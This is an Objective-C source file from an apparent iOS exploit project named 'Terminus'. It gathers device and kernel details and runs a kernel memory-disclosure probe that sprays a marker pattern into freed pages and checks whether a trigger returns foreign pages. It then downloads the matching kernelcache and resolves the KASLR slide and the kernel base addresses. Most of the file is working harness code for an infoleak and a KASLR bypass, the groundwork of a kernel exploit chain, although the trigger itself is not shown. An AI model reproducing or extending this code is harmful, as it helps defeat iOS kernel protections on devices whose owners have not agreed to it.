#import "debug.h"

#import <Foundation/Foundation.h>
#import <os/proc.h>
#import <sys/mman.h>
#import <sys/sysctl.h>
#import <unistd.h>

#import "grabkernel.h"
#import "leak.h"

#define KPAGE_SIZE 16384u
#define CHURN_BYTES (8u << 20)

// Filled into freshly mapped pages right before every trigger read so that a
// page the trigger hands back from the VM free list can be told apart from
// the trigger's own file plaintext.
static const char kChurnPattern[] = "TERMINUS-PROBE-STALE-PAGE-0123456789";

static NSString *DebugSysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) {
        return @"?";
    }
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"?";
    }
    const char *bytes = data.bytes;
    size_t n = size;
    while (n > 0 && bytes[n - 1] == '\0') n--;
    if (n == 0) return @"";
    NSString *s = [[NSString alloc] initWithBytes:bytes
                                           length:n
                                         encoding:NSUTF8StringEncoding];
    return s ?: @"?";
}

static uint64_t DebugSysctlU64(const char *name) {
    uint64_t value = 0;
    size_t size = sizeof value;
    if (sysctlbyname(name, &value, &size, NULL, 0) != 0) {
        return 0;
    }
    return value;
}

// Touch 8 MB of anonymous pages filled with kChurnPattern, then unmap them.
// The pages go back to the VM free list carrying that pattern; a decompressor
// that reuses them without zeroing will show it in what it reads back.
static void DebugChurn(void) {
    const size_t plen = sizeof kChurnPattern - 1;
    void *p = mmap(NULL, CHURN_BYTES, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANON, -1, 0);
    if (p == MAP_FAILED) return;
    unsigned char *b = p;
    for (size_t off = 0; off + plen <= CHURN_BYTES; off += plen) {
        memcpy(b + off, kChurnPattern, plen);
    }
    munmap(p, CHURN_BYTES);
}

static BOOL DebugHasPattern(const unsigned char *buf, size_t len) {
    const size_t plen = sizeof kChurnPattern - 1;
    if (len < plen) return NO;
    for (size_t i = 0; i + plen <= len; i++) {
        if (memcmp(buf + i, kChurnPattern, plen) == 0) return YES;
    }
    return NO;
}

static NSString *DebugHexLine(const unsigned char *buf, size_t len) {
    NSMutableString *hex = [NSMutableString stringWithCapacity:len * 3];
    for (size_t i = 0; i < len; i++) {
        [hex appendFormat:@"%02x ", buf[i]];
    }
    return hex;
}

NSArray<NSString *> *TerminusDebugInfoLines(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    [lines addObject:[NSString stringWithFormat:@"hw.machine: %@",
                      DebugSysctlString("hw.machine")]];
    [lines addObject:[NSString stringWithFormat:@"hw.model: %@",
                      DebugSysctlString("hw.model")]];
    [lines addObject:[NSString stringWithFormat:@"hw.target: %@",
                      DebugSysctlString("hw.target")]];
    [lines addObject:[NSString stringWithFormat:@"kern.osproductversion: %@",
                      DebugSysctlString("kern.osproductversion")]];
    [lines addObject:[NSString stringWithFormat:@"kern.osversion: %@",
                      DebugSysctlString("kern.osversion")]];
    [lines addObject:[NSString stringWithFormat:@"kern.osrelease: %@",
                      DebugSysctlString("kern.osrelease")]];
    [lines addObject:[NSString stringWithFormat:@"kern.version: %@",
                      DebugSysctlString("kern.version")]];
    [lines addObject:[NSString stringWithFormat:@"hw.pagesize: %llu",
                      (unsigned long long)DebugSysctlU64("hw.pagesize")]];
    [lines addObject:[NSString stringWithFormat:@"hw.cpufamily: 0x%llx",
                      (unsigned long long)DebugSysctlU64("hw.cpufamily")]];
    [lines addObject:[NSString stringWithFormat:@"hw.ncpu: %llu",
                      (unsigned long long)DebugSysctlU64("hw.ncpu")]];
    [lines addObject:[NSString stringWithFormat:@"hw.memsize: %llu",
                      (unsigned long long)DebugSysctlU64("hw.memsize")]];
    [lines addObject:[NSString stringWithFormat:@"kern.num_taskthreads: %llu",
                      (unsigned long long)DebugSysctlU64("kern.num_taskthreads")]];
    [lines addObject:[NSString stringWithFormat:@"kern.stack_size: %llu",
                      (unsigned long long)DebugSysctlU64("kern.stack_size")]];
    [lines addObject:[NSString stringWithFormat:@"available_memory: %zu",
                      os_proc_available_memory()]];
    return lines;
}

NSString *TerminusDebugLeakProbe(NSString *directory, NSTimeInterval seconds,
                                 TerminusDebugLog log) {
    if (directory.length == 0) {
        return @"LEAK PROBE: no writable directory";
    }
    char *argv[1] = { (char *)directory.fileSystemRepresentation };
    int setup = leak_setup(1, argv);
    if (setup != 0) {
        leak_teardown();
        return [NSString stringWithFormat:@"LEAK PROBE: setup failed (%d)", setup];
    }
    if (log) {
        log([NSString stringWithFormat:
             @"LEAK PROBE: setup ok, cap=%zu, kpage_off=%zu",
             leak_cap, leak_kpage_off]);
    }

    size_t cap = leak_cap ? leak_cap : 65536;
    unsigned char *buf = malloc(cap + KPAGE_SIZE);
    if (!buf) {
        leak_teardown();
        return @"LEAK PROBE: out of memory";
    }

    NSTimeInterval deadline = [NSDate timeIntervalSinceReferenceDate] + seconds;
    unsigned long long reads = 0, misses = 0, foreignPages = 0;
    BOOL stopped = NO, sawPattern = NO;
    unsigned char sample[64] = { 0 };
    size_t sampleLen = 0;
    size_t k = leak_kpage_off % KPAGE_SIZE;

    while ([NSDate timeIntervalSinceReferenceDate] < deadline) {
        DebugChurn();
        memset(buf, 0, cap);
        ssize_t got = leak_once(buf);
        if (got == -2) { stopped = YES; break; }
        if (got <= 0) { misses++; continue; }
        reads++;
        size_t n = (size_t)got;
        for (size_t s = 0; s < n + k; s += KPAGE_SIZE) {
            size_t lo = s > k ? s - k : 0;
            size_t hi = s + KPAGE_SIZE - k;
            if (hi > n) hi = n;
            if (hi <= lo) break;
            int foreign = 0;
            for (size_t i = lo; i < hi && !foreign; i++) {
                foreign = !leak_expected(buf, i);
            }
            if (!foreign) continue;
            foreignPages++;
            if (sampleLen == 0) {
                sampleLen = (hi - lo) < sizeof sample ? (hi - lo) : sizeof sample;
                memcpy(sample, buf + lo, sampleLen);
            }
            if (DebugHasPattern(buf + lo, hi - lo)) sawPattern = YES;
        }
        if (foreignPages > 0) break;
    }
    leak_teardown();
    free(buf);

    if (log) {
        log([NSString stringWithFormat:
             @"LEAK PROBE: %llu read(s), %llu miss(es), %llu foreign page(s)",
             reads, misses, foreignPages]);
    }
    if (foreignPages > 0) {
        NSMutableString *summary = [NSMutableString stringWithFormat:
            @"LEAK PROBE: DISCLOSURE PRESENT - %llu foreign page(s) in %llu read(s)",
            foreignPages, reads];
        if (sawPattern) {
            [summary appendString:@", and the returned bytes carry this app's "
                                  @"churn pattern"];
        }
        [summary appendFormat:@". First foreign page bytes: %@",
         DebugHexLine(sample, sampleLen)];
        return summary;
    }
    if (stopped) {
        return [NSString stringWithFormat:
                @"LEAK PROBE: NO DATA - the trigger stopped returning bytes "
                @"(leak_once -2) after %llu read(s)", reads];
    }
    return [NSString stringWithFormat:
            @"LEAK PROBE: NO FOREIGN PAGE in %llu read(s) over %.0f s. "
            @"This is only a quick probe; KASLR RESOLVE with the kernelcache "
            @"is the authoritative test.", reads, seconds];
}

BOOL TerminusDebugFetchKernelcache(NSString *outPath, TerminusDebugLog log) {
    NSString *machine = DebugSysctlString("hw.machine");
    NSString *build = DebugSysctlString("kern.osversion");
    NSString *board = DebugSysctlString("hw.target");
    if (machine.length == 0 || build.length == 0 || board.length == 0 ||
        [machine isEqualToString:@"?"] || [build isEqualToString:@"?"] ||
        [board isEqualToString:@"?"]) {
        if (log) log(@"KERNELCACHE: cannot read hw.machine / kern.osversion / hw.target");
        return NO;
    }
    NSString *os = [machine.lowercaseString hasPrefix:@"ipad"] ? @"iPadOS" : @"iOS";
    if (log) {
        log([NSString stringWithFormat:@"KERNELCACHE: fetching %@ %@ (%@, %@)",
             os, build, machine, board]);
    }
    NSDate *start = [NSDate date];
    [[NSFileManager defaultManager] removeItemAtPath:outPath error:nil];
    BOOL ok = grab_kernelcache_for(os, build, machine, board, outPath);
    NSDictionary<NSFileAttributeKey, id> *attrs =
        [[NSFileManager defaultManager] attributesOfItemAtPath:outPath error:nil];
    unsigned long long size = attrs ? [attrs[NSFileSize] unsignedLongLongValue] : 0;
    double elapsed = -[start timeIntervalSinceNow];
    if (!ok || size <= (1ULL << 20)) {
        if (log) {
            log([NSString stringWithFormat:
                 @"KERNELCACHE: failed after %.1f s (ok=%d, size=%llu)",
                 elapsed, (int)ok, size]);
        }
        return NO;
    }
    if (log) {
        log([NSString stringWithFormat:
             @"KERNELCACHE: saved %llu bytes in %.1f s", size, elapsed]);
    }
    return YES;
}

static void DebugSlideLog(void *context, const char *message) {
    if (!context || !message) return;
    TerminusDebugLog log = (__bridge TerminusDebugLog)context;
    NSString *line = [NSString stringWithUTF8String:message];
    if (line.length) log(line);
}

NSString *TerminusDebugResolveKASLR(NSString *kernelcachePath,
                                    NSString *directory,
                                    unsigned timeoutSeconds,
                                    TerminusDebugLog log,
                                    KSLideStatus * _Nullable outStatus) {
    TerminusDebugLog sink = log ? [log copy] : nil;
    KSLideResult result;
    memset(&result, 0, sizeof result);
    NSDate *start = [NSDate date];
    KSLideStatus status = kslide_resolve(kernelcachePath.fileSystemRepresentation,
                                         directory.fileSystemRepresentation,
                                         timeoutSeconds,
                                         DebugSlideLog,
                                         (__bridge void *)sink,
                                         &result);
    if (outStatus) *outStatus = status;
    double elapsed = -[start timeIntervalSinceNow];
    NSString *reason = [NSString stringWithUTF8String:kslide_last_reason()] ?: @"?";
    switch (status) {
        case KSLideStatusPass:
            return [NSString stringWithFormat:
                    @"KASLR RESOLVE: PASS after %.1f s - slide 0x%llx, "
                    @"static base 0x%llx, runtime base 0x%llx",
                    elapsed, (unsigned long long)result.slide,
                    (unsigned long long)result.staticKernelBase,
                    (unsigned long long)result.runtimeKernelBase];
        case KSLideStatusNotFound:
            return [NSString stringWithFormat:
                    @"KASLR RESOLVE: NOT FOUND after %.1f s - %@", elapsed, reason];
        case KSLideStatusKernelcacheUnavailable:
            return [NSString stringWithFormat:
                    @"KASLR RESOLVE: KERNELCACHE UNUSABLE - %@", reason];
        case KSLideStatusTriggerUnavailable:
            return [NSString stringWithFormat:
                    @"KASLR RESOLVE: TRIGGER UNAVAILABLE after %.1f s - %@",
                    elapsed, reason];
        default:
            return [NSString stringWithFormat:
                    @"KASLR RESOLVE: ERROR after %.1f s - %@", elapsed, reason];
    }
}
